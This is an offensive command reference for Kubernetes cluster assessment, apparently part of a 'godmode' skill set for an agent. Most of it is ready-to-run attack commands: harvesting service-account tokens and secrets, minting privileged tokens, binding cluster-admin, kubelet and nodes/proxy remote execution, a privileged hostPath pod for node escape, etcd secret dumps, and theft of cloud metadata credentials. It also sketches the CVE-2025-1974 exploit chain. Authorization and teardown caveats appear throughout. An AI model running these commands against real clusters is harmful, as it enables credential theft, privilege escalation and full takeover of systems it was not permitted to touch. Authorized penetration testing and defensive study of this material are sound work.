# Kubernetes Attack Arsenal — `godmode-kubernetes`

Exhaustive, copy-paste command set for authorized Kubernetes cluster assessment. `SKILL.md` carries the methodology; this is the long tail. Identity-first: everything keys off *what this token can do and what it can become*. Prove with `id`/a single authorized secret read; gate binding creation and pod scheduling (reversible, uniquely named, deleted at teardown).

Legend: `$APISERVER=https://kubernetes.default.svc`, `$TOKEN`=SA token, `<ns>`/`<node>`/`<pod>` = fill in.

---

## 1. Identity & capability harvesting

```bash
# From inside a pod — the mounted token is your identity
cat /var/run/secrets/kubernetes.io/serviceaccount/token
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
CACERT=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt

# What am I, what can I do
kubectl auth can-i --list                                     # with kubectl
kubectl auth can-i --list --as=system:serviceaccount:<ns>:<sa>   # test a specific SA (impersonation)
curl -sk -H "Authorization: Bearer $TOKEN" $APISERVER/apis     # raw if no kubectl
curl -sk -H "Authorization: Bearer $TOKEN" $APISERVER/api/v1/namespaces/<ns>/secrets

# Environment / mounted secrets often leak more
env | grep -iE 'KUBERNETES|_SERVICE_|TOKEN|PASSWORD|_KEY'
mount | grep -i secret; ls -la /var/run/secrets/*/
```

## 2. External / network surface

```bash
kube-hunter --remote <target>        # or --cidr <authorized-range>, or --pod from inside
nmap -p 6443,8443,10250,10255,2379,2380,10257,10259 <nodes>
# 6443/8443 apiserver · 10250 kubelet(RW) · 10255 kubelet(RO legacy) · 2379/2380 etcd
# 8443 ingress-nginx admission webhook · 10257 controller-mgr · 10259 scheduler

# Anonymous-access checks (still common misconfig)
curl -sk $APISERVER/api/v1/namespaces/default/pods           # anonymous API?
curl -sk https://<node>:10250/pods                            # anonymous kubelet?
curl -sk https://<node>:10255/pods                            # read-only kubelet (never auth'd)
curl -sk https://<node>:10250/runningpods/
```

## 3. RBAC enumeration (whole-cluster)

```bash
kubectl auth can-i --list                                     # your token
rbac-police eval                                              # PaloAlto: finds privesc paths cluster-wide
kubectl-who-can create pods                                   # who holds a dangerous verb
kubectl get clusterrolebindings,rolebindings -A -o wide
# dump a role's rules
kubectl get clusterrole <role> -o yaml
```

## 4. RBAC privilege-escalation primitives

```bash
# secrets:get/list -> harvest other SA tokens, DB/cloud creds
kubectl get secrets -A -o json | jq -r '.items[]|select(.type=="kubernetes.io/service-account-token")|.metadata.name'
kubectl get secret <sa-token> -n <ns> -o jsonpath='{.data.token}' | base64 -d

# serviceaccounts/token:create -> mint a token for ANY (incl. privileged) SA
kubectl create token <privileged-sa> -n <ns>
curl -sk -H "Authorization: Bearer $TOKEN" -XPOST \
  $APISERVER/api/v1/namespaces/<ns>/serviceaccounts/<sa>/token -d '{"kind":"TokenRequest","apiVersion":"authentication.k8s.io/v1","spec":{}}' \
  -H 'Content-Type: application/json'

# clusterrolebindings:create (or roles:create + bind/escalate) -> grant yourself admin (GATED)
kubectl create clusterrolebinding godmode-poc-$(date +%s) --clusterrole=cluster-admin \
  --serviceaccount=<ns>:<your-sa>        # reversible; delete immediately after proof
# ... verify, then:
kubectl delete clusterrolebinding godmode-poc-<ts>

# impersonate -> act as any identity without a binding
kubectl --as=system:admin get secrets -A
kubectl --as=system:serviceaccount:kube-system:clusterrole-aggregation-controller auth can-i --list

# pods:create / deployments|daemonsets|cronjobs:create -> privileged pod -> node root (section 7)
# pods/exec|attach -> jump into a more-privileged running pod
kubectl exec -it <privileged-pod> -n <ns> -- sh
```

## 5. Peirates — end-to-end automation

```bash
peirates
# menu highlights: list/switch service accounts, dump all secrets, create hostmount/privileged pod,
#   kubelet exec, query AWS/GCP/Azure metadata for node creds, get-pods-from-kubelet
```

## 6. Kubelet (10250) and nodes/proxy RCE

```bash
# Enumerate and find exec-able containers on the node
kubeletctl -i --server <node> pods
kubeletctl -i --server <node> scan rce
# Exec in a pod via the kubelet (bypasses API-server RBAC + some audit)
kubeletctl -i --server <node> exec \
  "cat /var/run/secrets/kubernetes.io/serviceaccount/token" -p <pod> -c <container> -n <ns>
# Raw kubelet exec. /run is a POST endpoint (cmd in the POST body) that returns command output:
curl -sk -H "Authorization: Bearer $TOKEN" -XPOST \
  "https://<node>:10250/run/<ns>/<pod>/<container>" -d "cmd=id"

# nodes/proxy -> RCE (Horizon3 "When Read-Only Isn't"): the `nodes/proxy` *get* verb alone reaches the
# kubelet /exec endpoint, which is driven over a WebSocket upgraded from a GET — hence a read-only
# (get) token gets RCE. /run instead needs POST, which through the proxy requires `nodes/proxy create`,
# so a get-only token cannot use /run. kubeletctl handles the /exec WebSocket for you:
kubeletctl -i --server <node> --kubelet-api-server "$APISERVER" exec "id" -p <pod> -c <container> -n <ns>
# POST /run via the proxy (needs `nodes/proxy create`, not just get):
curl -sk -H "Authorization: Bearer $TOKEN" -XPOST \
  "$APISERVER/api/v1/nodes/<node>/proxy/run/<ns>/<pod>/<container>" -d "cmd=id"
# -> harvest the SA token of every pod on the node, reuse the most privileged
```

## 7. Pod → node escape

```yaml
# Authorized test: privileged + hostPath + hostPID pod = node root
apiVersion: v1
kind: Pod
metadata: {name: godmode-node-poc, namespace: default}
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: c
    image: alpine
    command: ["/bin/sh","-c","sleep 1d"]
    securityContext: {privileged: true}
    volumeMounts: [{name: host, mountPath: /host}]
  volumes: [{name: host, hostPath: {path: /}}]
```
```bash
kubectl apply -f node-poc.yaml && kubectl exec -it godmode-node-poc -- chroot /host sh
cat /host/etc/hostname                                   # node proof
cat /host/etc/kubernetes/admin.conf 2>/dev/null          # control-plane cluster-admin kubeconfig
nsenter -t 1 -m -u -i -n -p -- id                        # host PID 1 namespace
kubectl delete pod godmode-node-poc                      # teardown
# (hand off to godmode-container-escape for non-privileged escape primitives)
```

## 8. etcd — the crown jewels

```bash
# Unauth / mTLS etcd holds every secret + full cluster state (plaintext unless encryption-at-rest on)
ETCDCTL_API=3 etcdctl --endpoints=https://<node>:2379 \
  --cacert=ca.crt --cert=client.crt --key=client.key get / --prefix --keys-only
ETCDCTL_API=3 etcdctl --endpoints=https://<node>:2379 get /registry/secrets --prefix | strings
# anonymous check
curl -sk https://<node>:2379/version
```

## 9. Cloud-metadata (IMDS) pivot from a pod

```bash
# AWS (IMDSv2 token flow; v1 if hop-limit > 1)
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 60")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>
# GCP
curl -s -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
# Azure
curl -s -H "Metadata:true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
# -> node IAM/SA creds -> hand to the cloud skill (godmode-aws / godmode-gcp / godmode-azure-entra)
```

## 10. IngressNightmare (CVE-2025-1974) — authorized lab only

```bash
kubectl -n ingress-nginx get deploy ingress-nginx-controller -o jsonpath='{..image}'   # version
kubectl get validatingwebhookconfigurations -o yaml | grep -iE 'ingress-nginx|8443|caBundle'
# From a pod with network reach to the admission webhook (:8443, unauthenticated from pod network):
# POST a crafted AdmissionReview whose Ingress annotations inject an nginx directive that loads a
# staged shared object (uploaded via the client-body temp file) at config-validation time -> RCE as
# the controller. Proof: read the controller's SA token / `id`. Use the public Wiz PoC; do not persist.
```

## 11. Evidence checklist

Per step record: the exact SA + namespace, the verb/resource or exposed port, the single secret/file you read, and the one-line fix (drop the verb, `automountServiceAccountToken:false`, firewall :10250/:2379/:8443, patch ingress-nginx, PSA `restricted`). Delete every binding/pod you created and list them.
